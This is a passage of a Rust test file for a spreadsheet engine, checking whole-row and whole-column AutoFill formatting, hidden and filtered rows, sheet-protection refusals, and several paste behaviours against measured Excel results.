    s.execute("edit.autoFill", json!({"source": "3:4", "target": "3:9"})).unwrap();
    filled(&mut s);
    s.execute("edit.undo", json!({})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!(sh.rows, before);
    assert_eq!(sh.style_id(CellRef::parse("C8").unwrap()), green);
    assert_eq!(v(&s, "A5"), Value::Empty);
    assert_eq!(v(&s, "A8"), Value::Number(6.));
    s.execute("edit.redo", json!({})).unwrap();
    filled(&mut s);
}

/// AutoFill of a cell range in the same rows writes cells only: the rows keep their height and style.
#[test]
fn partial_row_autofill_keeps_destination_row_formatting() {
    let mut s = s();
    let [red, blue, green] = whole_row_autofill_fixture(&mut s);
    let before = s.doc().unwrap().wb.sheet(0).unwrap().rows.clone();
    s.execute("edit.autoFill", json!({"source": "A3:B4", "target": "A3:B9"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!(sh.rows, before);
    assert_eq!([sh.style_id(CellRef::parse("A5").unwrap()), sh.style_id(CellRef::parse("B8").unwrap())], [red, blue]);
    assert_eq!([sh.style_id(CellRef::parse("C5").unwrap()), sh.style_id(CellRef::parse("C8").unwrap())], [Default::default(), green]);
    assert_eq!(v(&s, "A9"), Value::Number(7.));
}

/// Not measured: upward fills line the rows up as the cell fill does (the row above the source
/// takes its last row), and Fill Without Formatting leaves the rows alone.
#[test]
fn whole_row_autofill_upward_and_without_formatting() {
    let mut s = s();
    let [red, blue, _] = whole_row_autofill_fixture(&mut s);
    let before = s.doc().unwrap().wb.sheet(0).unwrap().rows.clone();
    s.execute("edit.autoFill", json!({"source": "3:4", "target": "3:9", "mode": "values"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().rows, before);
    // A one-row extension of the two-row source starts with its last line, not its first.
    s.execute("edit.autoFill", json!({"source": "3:4", "target": "2:4"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!((sh.rows[&1].style, sh.style_id(CellRef::new(1, 0))), (Some(blue), blue));
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.autoFill", json!({"source": "3:4", "target": "1:4"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!([0, 1].map(|r| sh.rows.get(&r).and_then(|l| l.style)), [Some(red), Some(blue)]);
    assert_eq!([0, 1].map(|r| sh.style_id(CellRef::new(r, 0))), [red, blue]);
    assert_eq!([sh.row_height(0), sh.row_height(1)], [40., 38. * 4. / 3.]);
}

/// Inferred: a whole column repeats its width and style, and an absent source
/// column restores the defaults when it replaces custom geometry.
#[test]
fn whole_column_autofill_repeats_source_column_formatting() {
    use gridcraft_model::{LineInfo, Style};

    let mut s = s();
    s.execute("cell.set", json!({"cell": "B1", "input": "1"})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut bold = Style::default();
    bold.font.bold = true;
    let bold = wb.styles.intern(bold);
    let sh = wb.sheet_mut(0).unwrap();
    sh.cols.insert(1, LineInfo { size: Some(123.), style: Some(bold), ..Default::default() });
    sh.cols.insert(3, LineInfo { size: Some(45.), ..Default::default() });
    sh.cols.insert(4, LineInfo { size: Some(55.), style: Some(bold), ..Default::default() });
    s.execute("edit.autoFill", json!({"source": "B:C", "target": "B:E"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!([sh.col_width(3), sh.col_width(4)], [123., sh.default_col_width]);
    assert_eq!([sh.cols.get(&3).and_then(|l| l.style), sh.cols.get(&4).and_then(|l| l.style)], [Some(bold), None]);
    assert_eq!(sh.style_id(CellRef::parse("D10").unwrap()), bold);
    assert_eq!(v(&s, "D1"), Value::Number(1.));
    s.execute("edit.undo", json!({})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!([sh.col_width(3), sh.col_width(4)], [45., 55.]);
    assert_eq!([sh.cols.get(&3).and_then(|l| l.style), sh.cols.get(&4).and_then(|l| l.style)], [None, Some(bold)]);
    assert_eq!(v(&s, "D1"), Value::Empty);
    assert_line_edit_refused(&mut s, "edit.autoFill", json!({"source": "B:B", "target": "B:F"}), "range too large");
}

/// X64, measured in Excel for Mac 16.115.2 (object-model measurement of a synthetic workbook,
/// `Range("3:4").AutoFill Range("3:9")`, default fill): the whole-row fixture with source row 4
/// hidden, destination row 8 hidden beforehand, or both. Row 8 starts with -81 and -82 in all
/// three cases. Each destination row takes the Hidden flag and height of its source pattern row:
/// a hidden source hides rows 6 and 8 (`RowHeight` 0), and a visible source shows row 8 at 38 pt. Cells
/// and styles fill as without hidden rows. Every row read `OutlineLevel` 1 and `ShowDetail`
/// true before and after, so the outline is not exercised here.
fn assert_whole_row_autofill_visibility(source_hidden: bool, dest_hidden: bool) {
    let mut s = s();
    let [red, blue, _] = whole_row_autofill_fixture(&mut s);
    s.execute("cell.set", json!({"cell": "A8", "input": "-81"})).unwrap();
    s.execute("cell.set", json!({"cell": "B8", "input": "-82"})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let rows = &mut wb.sheet_mut(0).unwrap().rows;
    rows.get_mut(&3).unwrap().hidden = source_hidden;
    rows.get_mut(&7).unwrap().hidden = dest_hidden;
    let before = rows.clone();
    s.execute("edit.autoFill", json!({"source": "3:4", "target": "3:9"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let blue_height = if source_hidden { 0. } else { 38. * 4. / 3. };
    for (row, (height, style)) in (4..=8).zip([(40., red), (blue_height, blue), (40., red), (blue_height, blue), (40., red)]) {
        assert_eq!(sh.row_height(row), height, "row {}", row + 1);
        assert_eq!(sh.is_row_hidden(row), style == blue && source_hidden, "row {}", row + 1);
        assert_eq!(sh.rows[&row].size, Some(if style == red { 40. } else { 38. * 4. / 3. }), "row {}", row + 1);
        assert_eq!((sh.rows[&row].outline, sh.rows[&row].collapsed), (0, false), "row {}", row + 1);
        assert_eq!(sh.style_id(CellRef::new(row, 0)), style, "row {}", row + 1);
    }
    assert_eq!(sh.is_row_hidden(3), source_hidden, "source row 4 keeps its flag");
    let after = sh.rows.clone();
    assert_eq!([v(&s, "A8"), v(&s, "B8")], [Value::Number(6.), Value::Number(12.)]);
    assert_eq!(s.execute("cell.get", json!({"cell": "B8"})).unwrap()["formula"], "=A8*2");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().rows, before, "undo");
    assert_eq!([v(&s, "A8"), v(&s, "B8")], [Value::Number(-81.), Value::Number(-82.)]);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().rows, after, "redo");
    assert_eq!([v(&s, "A8"), v(&s, "B8")], [Value::Number(6.), Value::Number(12.)]);
}

#[test]
fn whole_row_autofill_hides_rows_paired_with_a_hidden_source_row() {
    assert_whole_row_autofill_visibility(true, false);
}

#[test]
fn whole_row_autofill_shows_a_hidden_destination_paired_with_a_visible_source_row() {
    assert_whole_row_autofill_visibility(false, true);
}

#[test]
fn whole_row_autofill_keeps_a_hidden_destination_paired_with_a_hidden_source_row() {
    assert_whole_row_autofill_visibility(true, true);
}

#[test]
fn whole_row_autofill_keeps_filter_hidden_destination_rows_hidden() {
    let mut s = s();
    let [_, blue, _] = whole_row_autofill_fixture(&mut s);
    s.execute("range.setValues", json!({"range": "C6", "values": [["Tag"], ["keep"], ["excluded"]]})).unwrap();
    s.execute("cell.set", json!({"cell": "C4", "input": "excluded"})).unwrap();
    s.execute("data.filter", json!({"range": "C6:C8"})).unwrap();
    assert_eq!(s.execute("data.filterBy", json!({"column": "C", "values": ["keep"]})).unwrap()["hiddenRows"], 1);
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.sheet_mut(0).unwrap().rows.entry(8).or_default().hidden = true;
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.is_row_filtered(7));
    assert!(sh.is_row_hidden(8) && !sh.is_row_filtered(8));

    s.execute("edit.autoFill", json!({"source": "3:4", "target": "3:9"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.is_row_filtered(7), "row 8 stays filter-hidden");
    assert_eq!((sh.rows[&7].size, sh.rows[&7].style), (Some(38. * 4. / 3.), Some(blue)));
    assert!(!sh.is_row_hidden(8), "row 9 was hidden by hand and is shown again");
}

/// Not measured: an upward fill whose pattern pairs destination rows with a source row that has
/// no record resets them to the default line, except that a row a table filter hides stays hidden.
/// A row hidden by hand outside every filter span is shown again.
#[test]
fn whole_row_upward_autofill_keeps_table_filter_hidden_rows_and_shows_manual_ones() {
    use gridcraft_model::LineInfo;

    let mut s = s();
    s.execute("range.setValues", json!({"range": "C10", "values": [["Tag"], ["keep"], ["drop"], ["keep"]]})).unwrap();
    s.execute("insert.table", json!({"range": "C10:C13", "name": "Tags", "header": true})).unwrap();
    s.execute("data.filterBy", json!({"table": "Tags", "column": "C", "values": ["keep"]})).unwrap();
    s.execute("range.setValues", json!({"range": "A15", "values": [[1], [2]]})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let rows = &mut wb.sheet_mut(0).unwrap().rows;
    rows.insert(14, LineInfo { size: Some(40.), custom: true, ..Default::default() });
    rows.insert(13, LineInfo { size: Some(60.), custom: true, hidden: true, ..Default::default() });
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.is_row_filtered(11) && sh.is_row_hidden(13) && !sh.is_row_filtered(13));
    assert!(!sh.rows.contains_key(&15), "source row 16 has no record");

    // Rows 12 and 14 line up with source row 16; row 13 with source row 15.
    s.execute("edit.autoFill", json!({"source": "15:16", "target": "12:16"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.is_row_filtered(11), "row 12 stays table-filter hidden");
    assert_eq!((sh.rows[&11].size, sh.rows[&11].custom), (None, false));
    assert_eq!(sh.rows.get(&12).map(|l| (l.size, l.hidden)), Some((Some(40.), false)));
    assert!(!sh.rows.contains_key(&13), "row 14, hidden by hand, resets to the default line");
}

/// Not measured: AutoFill leaves the outline level and the collapsed-summary marker on the
/// destination row, even though its visibility now follows the source row.
#[test]
fn whole_row_autofill_keeps_destination_outline() {
    let mut s = s();
    whole_row_autofill_fixture(&mut s);
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let dest = wb.sheet_mut(0).unwrap().rows.get_mut(&7).unwrap();
    dest.hidden = true;
    dest.outline = 1;
    dest.collapsed = true;
    s.execute("edit.autoFill", json!({"source": "3:4", "target": "3:9"})).unwrap();
    let line = s.doc().unwrap().wb.active().unwrap().rows[&7];
    assert_eq!((line.hidden, line.outline, line.collapsed), (false, 1, true));
}

/// Whole-row Paste of the AutoFill fixture is unchanged by X64: it still moves each source row's
/// visibility, outline level and collapsed marker onto its destination row (X25, X44).
#[test]
fn whole_row_paste_of_hidden_rows_still_moves_visibility_and_outline() {
    let mut s = s();
    let [red, blue, _] = whole_row_autofill_fixture(&mut s);
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let rows = &mut wb.sheet_mut(0).unwrap().rows;
    let source = rows.get_mut(&3).unwrap();
    source.hidden = true;
    source.outline = 1;
    let dest = rows.get_mut(&7).unwrap();
    dest.hidden = true;
    dest.outline = 2;
    dest.collapsed = true;
    rows.insert(6, gridcraft_model::LineInfo { hidden: true, outline: 2, ..Default::default() });
    s.execute("edit.copy", json!({"range": "3:4"})).unwrap();
    s.execute("edit.paste", json!({"at": "A7"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let line = |r: u32| sh.rows[&r];
    assert_eq!((line(6).hidden, line(6).outline, line(6).collapsed, line(6).style), (false, 0, false, Some(red)));
    assert_eq!((line(7).hidden, line(7).outline, line(7).collapsed, line(7).style), (true, 1, false, Some(blue)));
    assert_eq!([sh.row_height(6), sh.row_height(7)], [40., 0.]);
    assert_eq!(line(7).size, Some(38. * 4. / 3.));
}

#[test]
fn autofill_formats_uses_inherited_source_style_for_whole_rows_only() {
    for (source, target, whole) in [("3:3", "3:5", true), ("C3", "C3:C5", false)] {
        let mut s = s();
        let [red, _, _] = whole_row_autofill_fixture(&mut s);
        s.execute("cell.set", json!({"cell": "C5", "input": "=3+4"})).unwrap();
        s.execute("edit.autoFill", json!({"source": source, "target": target, "mode": "formats"})).unwrap();
        assert_eq!(s.execute("cell.get", json!({"cell": "C5"})).unwrap()["formula"], "=3+4");
        let sh = s.doc().unwrap().wb.active().unwrap();
        assert_eq!(sh.style_id(CellRef::parse("C5").unwrap()), if whole { red } else { Default::default() });
        assert_eq!(sh.rows.get(&4).and_then(|l| l.style), whole.then_some(red));
    }
}

#[test]
fn autofill_values_uses_inherited_destination_style_for_whole_rows_only() {
    for (source, target, whole) in [("7:7", "7:8", true), ("C7", "C7:C8", false)] {
        let mut s = s();
        let [_, _, green] = whole_row_autofill_fixture(&mut s);
        s.execute("cell.set", json!({"cell": "C7", "input": "from above"})).unwrap();
        let before = s.doc().unwrap().wb.active().unwrap().rows.clone();
        s.execute("edit.autoFill", json!({"source": source, "target": target, "mode": "values"})).unwrap();
        assert_eq!(v(&s, "C8"), Value::from("from above"));
        let sh = s.doc().unwrap().wb.active().unwrap();
        assert_eq!(sh.style_id(CellRef::parse("C8").unwrap()), if whole { green } else { Default::default() });
        assert_eq!(sh.rows, before);
    }
}

fn assert_line_edit_refused(s: &mut Session, id: &str, params: Json, reason: &str) {
    let d = s.doc().unwrap();
    let (before, undo, redo, selection) = (d.wb.clone(), d.undo.len(), d.redo.len(), d.selection.clone());
    let result = s.execute(id, params);
    assert!(result.unwrap_err().to_string().contains(reason));
    let d = s.doc().unwrap();
    assert!(std::sync::Arc::ptr_eq(&d.wb, &before), "refusal must not commit any cells or lines");
    assert_eq!((d.undo.len(), d.redo.len()), (undo, redo));
    assert_eq!(d.selection.a1(), selection.a1());
}

#[test]
fn whole_row_autofill_refuses_inherited_protection_changes() {
    use gridcraft_model::{LineInfo, SheetProtection, Style};

    for (locked, hidden) in [(false, false), (true, true)] {
        let mut s = s();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let mut style = Style::default();
        style.protection.locked = locked;
        style.protection.hidden = hidden;
        let id = wb.styles.intern(style);
        let sh = wb.sheet_mut(0).unwrap();
        sh.rows.insert(2, LineInfo { size: Some(40.), style: Some(id), custom: true, ..Default::default() });
        sh.protection = Some(SheetProtection { format_rows: true, ..Default::default() });
        assert_line_edit_refused(&mut s, "edit.autoFill", json!({"source": "3:3", "target": "3:4"}), "can't change cell protection");
    }
}

#[test]
fn whole_row_paste_refuses_inherited_protection_changes() {
    use gridcraft_model::{LineInfo, SheetProtection, Style};

    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut unlocked = Style::default();
    unlocked.protection.locked = false;
    let id = wb.styles.intern(unlocked);
    let sh = wb.sheet_mut(0).unwrap();
    sh.rows.insert(2, LineInfo { style: Some(id), ..Default::default() });
    sh.protection = Some(SheetProtection { format_rows: true, ..Default::default() });
    s.execute("edit.copy", json!({"range": "3:3"})).unwrap();
    assert_line_edit_refused(&mut s, "edit.paste", json!({"at": "A4"}), "can't change cell protection");
}

#[test]
fn whole_row_transfer_checks_whether_explicit_style_still_masks_line_protection() {
    use gridcraft_model::{LineInfo, SheetProtection, Style};

    for (paste, retain_mask) in [(false, false), (true, false), (false, true)] {
        let mut s = s();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let mut unlocked = Style::default();
        unlocked.protection.locked = false;
        let unlocked = wb.styles.intern(unlocked);
        let mut locked = Style::default();
        locked.font.bold = true;
        let locked = wb.styles.intern(locked);
        let sh = wb.sheet_mut(0).unwrap();
        // A4 is the only position where the line replacement can change inherited flags.
        for col in 1..gridcraft_core::MAX_COLS {
            sh.cols.insert(col, LineInfo { style: Some(unlocked), ..Default::default() });
        }
        sh.rows.insert(2, LineInfo { style: Some(unlocked), ..Default::default() });
        let at = CellRef::parse("A4").unwrap();
        sh.set_style(at, locked);
        if retain_mask {
            sh.set_style(CellRef::parse("A3").unwrap(), locked);
        }
        sh.protection = Some(SheetProtection { format_rows: true, ..Default::default() });
        if paste {
            s.execute("edit.copy", json!({"range": "3:3"})).unwrap();
            assert_line_edit_refused(&mut s, "edit.paste", json!({"at": "A4"}), "can't change cell protection");
        } else {
            let params = json!({"source": "3:3", "target": "3:4", "mode": "formats"});
            if retain_mask {
                s.execute("edit.autoFill", params).unwrap();
                let sh = s.doc().unwrap().wb.active().unwrap();
                assert_eq!(sh.rows[&3].style, Some(unlocked));
                assert_eq!(sh.style_id(at), locked);
            } else {
                assert_line_edit_refused(&mut s, "edit.autoFill", params, "can't change cell protection");
            }
        }
    }
}

#[test]
fn whole_row_autofill_allows_formatting_with_unchanged_protection() {
    let mut s = s();
    let [red, _, _] = whole_row_autofill_fixture(&mut s);
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let sh = wb.sheet_mut(0).unwrap();
    sh.protection = Some(gridcraft_model::SheetProtection { format_rows: true, ..Default::default() });
    s.execute("edit.autoFill", json!({"source": "3:3", "target": "3:5", "mode": "formats"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!((sh.row_height(4), sh.style_id(CellRef::parse("C5").unwrap())), (40., red));
}

#[test]
fn whole_row_cut_compares_protection_for_the_final_lines() {
    use gridcraft_model::{LineInfo, SheetProtection, Style};

    for (unlocked, at) in [(false, "A4"), (true, "A8")] {
        let mut s = s();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let mut style = Style::default();
        style.protection.locked = false;
        style.font.bold = true;
        let id = wb.styles.intern(style);
        let sh = wb.sheet_mut(0).unwrap();
        for (row, size) in [(2, 40.), (3, 50.)] {
            sh.rows.insert(row, LineInfo { size: Some(size), style: Some(id), custom: true, ..Default::default() });
        }
        if !unlocked {
            // The vacated source falls back to column styles with the same nondefault flags.
            for col in 0..gridcraft_core::MAX_COLS {
                sh.cols.insert(col, LineInfo { style: Some(id), ..Default::default() });
            }
            sh.rows.insert(4, LineInfo { style: Some(id), ..Default::default() });
        }
        // The non-overlapping destination already has the same protection. Only the source
        // reset to default can change flags in this case.
        if unlocked {
            for row in 7..=8 {
                sh.rows.insert(row, LineInfo { style: Some(id), ..Default::default() });
            }
        }
        sh.protection = Some(SheetProtection { format_rows: true, ..Default::default() });
        s.execute("edit.cut", json!({"range": "3:4"})).unwrap();
        if unlocked {
            assert_line_edit_refused(&mut s, "edit.paste", json!({"at": at}), "can't change cell protection");
        } else {
            let at_source = CellRef::parse("A3").unwrap();
            assert_eq!(s.doc().unwrap().wb.active().unwrap().style_id(at_source), id);
            s.execute("edit.paste", json!({"at": at})).unwrap();
            let sh = s.doc().unwrap().wb.active().unwrap();
            assert!(!sh.rows.contains_key(&2));
            assert_eq!(sh.style_id(at_source), id);
            assert_eq!((sh.row_height(3), sh.rows[&3].style, sh.row_height(4), sh.rows[&4].style), (40., Some(id), 50., Some(id)));
        }
    }
}

#[test]
fn whole_row_autofill_refusal_leaves_cells_lines_and_history_unchanged() {
    let mut s = s();
    whole_row_autofill_fixture(&mut s);
    assert_line_edit_refused(&mut s, "edit.autoFill", json!({"source": "3:4", "target": "3:308"}), "range too large");
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.sheet_mut(0).unwrap().protection = Some(gridcraft_model::SheetProtection::default());
    assert_line_edit_refused(&mut s, "edit.autoFill", json!({"source": "3:4", "target": "3:9"}), "Formatting rows");
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.sheet_mut(0).unwrap().protection.as_mut().unwrap().format_rows = true;
    assert_line_edit_refused(&mut s, "edit.autoFill", json!({"source": "3:4", "target": "3:9"}), "trying to change is on a protected sheet");
}

/// A blank cell takes its row's style before its column's: a row style filled over a row
/// relocks the blank cells of an unlocked column unless a filled cell keeps them unlocked.
#[test]
fn whole_row_autofill_protection_follows_row_over_column_precedence() {
    use gridcraft_model::{LineInfo, SheetProtection, Style};

    for (column_unlocked, source_cell_unlocked, allowed) in [(true, false, false), (true, true, true), (false, false, true)] {
        let mut s = s();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let mut unlocked = Style::default();
        unlocked.protection.locked = false;
        let unlocked = wb.styles.intern(unlocked);
        let mut bold = Style::default();
        bold.font.bold = true;
        let bold = wb.styles.intern(bold);
        let sh = wb.sheet_mut(0).unwrap();
        sh.rows.insert(2, LineInfo { style: Some(bold), ..Default::default() });
        if column_unlocked {
            sh.cols.insert(2, LineInfo { style: Some(unlocked), ..Default::default() });
        }
        if source_cell_unlocked {
            sh.set_style(CellRef::parse("C3").unwrap(), unlocked);
        }
        sh.protection = Some(SheetProtection { format_rows: true, ..Default::default() });
        let params = json!({"source": "3:3", "target": "3:4"});
        if allowed {
            s.execute("edit.autoFill", params).unwrap();
            let sh = s.doc().unwrap().wb.active().unwrap();
            assert_eq!(sh.rows[&3].style, Some(bold));
            let c4 = sh.style_id(CellRef::parse("C4").unwrap());
            assert_eq!(c4, if column_unlocked { unlocked } else { bold });
        } else {
            assert_line_edit_refused(&mut s, "edit.autoFill", params, "can't change cell protection");
        }
    }
}

/// Whole-column AutoFill checks the inherited flags of a million blank cells without visiting them.
#[test]
fn whole_column_autofill_refuses_inherited_protection_changes() {
    use gridcraft_model::{LineInfo, SheetProtection, Style};

    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut hidden = Style::default();
    hidden.protection.hidden = true;
    let hidden = wb.styles.intern(hidden);
    let sh = wb.sheet_mut(0).unwrap();
    sh.cols.insert(1, LineInfo { size: Some(90.), style: Some(hidden), ..Default::default() });
    sh.protection = Some(SheetProtection { format_columns: true, ..Default::default() });
    assert_line_edit_refused(&mut s, "edit.autoFill", json!({"source": "B:B", "target": "B:C"}), "can't change cell protection");
}

/// A cut to another sheet resets its source lines: that reset alone may not change the source
/// sheet's inherited protection flags.
#[test]
fn cross_sheet_whole_row_cut_refuses_a_source_reset_that_changes_protection() {
    use gridcraft_model::{LineInfo, SheetProtection, Style};

    for protect_source in [true, false] {
        let mut s = s();
        s.execute("home.insertSheet", json!({"name": "Destination"})).unwrap();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let mut hidden = Style::default();
        hidden.protection.hidden = true;
        let hidden = wb.styles.intern(hidden);
        let source = wb.sheet_index("Sheet1").unwrap();
        let sh = wb.sheet_mut(source).unwrap();
        sh.rows.insert(2, LineInfo { size: Some(40.), custom: true, style: Some(hidden), ..Default::default() });
        if protect_source {
            sh.protection = Some(SheetProtection { format_rows: true, ..Default::default() });
        }
        s.execute("edit.cut", json!({"sheet": "Sheet1", "range": "3:3"})).unwrap();
        s.execute("sheet.activate", json!({"sheet": "Destination"})).unwrap();
        if protect_source {
            assert_line_edit_refused(&mut s, "edit.paste", json!({"at": "A5"}), "can't change cell protection");
        } else {
            s.execute("edit.paste", json!({"at": "A5"})).unwrap();
            let wb = &s.doc().unwrap().wb;
            assert!(!wb.sheet(source).unwrap().rows.contains_key(&2));
            let dest = wb.sheet(wb.sheet_index("Destination").unwrap()).unwrap();
            assert_eq!((dest.row_height(4), dest.rows[&4].style), (40., Some(hidden)));
        }
    }
}

/// ft-3ir.10.16: pasting whole columns walked every one of their 1,048,576 rows and added one
/// single-cell validation rule per pasted cell, re-cutting every rule each time (the fuzz run
/// aborted on a 34 GB allocation). Validation now pastes as ranges and only cells that hold
/// something are visited.
#[test]
fn whole_column_paste_with_validation_works_on_ranges() {
    let mut s = s();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    s.execute("cell.set", json!({"cell": "C1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "D1048576", "input": "2"})).unwrap();
    s.execute("cell.set", json!({"cell": "F100", "input": "old"})).unwrap();
    s.execute("data.validation", json!({"range": "C:C", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("data.validation", json!({"range": "F:H", "type": "list", "formula1": "\"a,b\""})).unwrap();
    s.execute("edit.copy", json!({"range": "C:D"})).unwrap();
    s.execute("edit.paste", json!({"at": "F1"})).unwrap();
    assert_eq!(v(&s, "F1"), Value::Number(1.0));
    assert_eq!(v(&s, "G1048576"), Value::Number(2.0));
    assert_eq!(v(&s, "F100"), Value::Empty, "the whole column is replaced, below the copied text too");
    // One rule per copied rule, over whole columns; G (D had no rule) has none; H keeps the list.
    assert_eq!(validation_areas(&s), ["C:C", "F:F", "H:H"]);
    assert!(!ok(&mut s, "F500", "-1"));
    assert!(ok(&mut s, "G500", "anything"));
    assert!(!ok(&mut s, "H500", "c"));
    assert_eq!(s.doc().unwrap().selection.a1(), "F:G");
    // Undo gives the list back over F:H.
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(validation_areas(&s), ["C:C", "F:H"]);
    assert_eq!(v(&s, "F100"), Value::Text("old".into()));
}

/// Paste Link of whole columns links the cells the columns hold, wherever they start.
#[test]
fn paste_link_of_whole_columns_links_the_used_rows() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "C5", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "C6", "input": "2"})).unwrap();
    s.execute("edit.copy", json!({"range": "C:C"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "all", "link": true, "at": "F1"})).unwrap();
    assert_eq!(v(&s, "F1"), Value::Number(0.0), "a link to a blank cell reads 0");
    assert_eq!(v(&s, "F5"), Value::Number(1.0));
    assert_eq!(v(&s, "F6"), Value::Number(2.0));
    assert_eq!(s.execute("cell.get", json!({"cell": "F5"})).unwrap()["input"], json!("=C5"));
}

/// A transposed paste clears the destination cells that line up with blank source cells.
#[test]
fn transposed_paste_clears_destination_cells_under_blank_source_cells() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "3"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "4"})).unwrap();
    s.execute("cell.set", json!({"cell": "E2", "input": "old"})).unwrap();
    s.execute("cell.set", json!({"cell": "F1", "input": "older"})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:B2"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "E1"})).unwrap();
    assert_eq!(v(&s, "E1"), Value::Number(1.0));
    assert_eq!(v(&s, "E2"), Value::Empty, "B1 was blank");
    assert_eq!(v(&s, "F1"), Value::Number(3.0));
    assert_eq!(v(&s, "F2"), Value::Number(4.0));
}

/// A copy tiled over a larger selection clears the non-blank destination cells under its blanks,
/// in every tile.
#[test]
fn tiled_paste_clears_destination_cells_under_blank_source_cells() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "x"})).unwrap();
    s.execute("cell.set", json!({"cell": "C4", "input": "y"})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A2"})).unwrap();
    s.execute("selection.set", json!({"range": "C1:C4"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(v(&s, "C1"), Value::Number(1.0));
    assert_eq!(v(&s, "C2"), Value::Empty);
    assert_eq!(v(&s, "C3"), Value::Number(1.0));
    assert_eq!(v(&s, "C4"), Value::Empty);
}

/// #3934: a row copied into a taller, narrower selection repeats down every selected row at the
/// copy's width, as in Excel; a column copied into a wider, shorter one repeats across.
#[test]
fn paste_into_a_narrower_selection_repeats_the_copy_down_its_rows() {
    for dest in ["A3:A6", "A3:B6"] {
        let mut s = s();
        s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2]]})).unwrap();
        s.execute("edit.copy", json!({"range": "A1:B1"})).unwrap();
        s.execute("selection.set", json!({"range": dest})).unwrap();
        let r = s.execute("edit.paste", json!({})).unwrap();
        assert_eq!(r["pasted"], json!("A3:B6"), "{dest}");
        for row in 3..=6 {
            assert_eq!(v(&s, &format!("A{row}")), Value::Number(1.0), "{dest} row {row}");
            assert_eq!(v(&s, &format!("B{row}")), Value::Number(2.0), "{dest} row {row}");
        }
        assert_eq!(v(&s, "A2"), Value::Empty);
        assert_eq!(v(&s, "A7"), Value::Empty);
    }
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2]]})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A2"})).unwrap();
    s.execute("selection.set", json!({"range": "C1:F1"})).unwrap();
    let r = s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(r["pasted"], json!("C1:F2"));
    for col in ["C", "D", "E", "F"] {
        assert_eq!(v(&s, &format!("{col}1")), Value::Number(1.0), "{col}1");
        assert_eq!(v(&s, &format!("{col}2")), Value::Number(2.0), "{col}2");
    }
}

/// #3934: repeating a wide copy down a narrow selection writes the copy's width on every row, so
/// the 4,000,000-cell limit on a tiled paste counts that area, not the selection's. Past it the
/// copy is pasted once, as a tiled paste over too large a selection already is.
#[test]
fn a_row_repeated_down_a_narrow_selection_is_bounded_by_the_area_it_fills() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1]]})).unwrap();
    s.execute("range.setValues", json!({"range": "P1", "values": [[2]]})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:P1"})).unwrap();
    // 300,000 rows selected, 4,800,000 cells once the copy's 16 columns are repeated down them.
    s.execute("selection.set", json!({"range": "A3:A300002"})).unwrap();
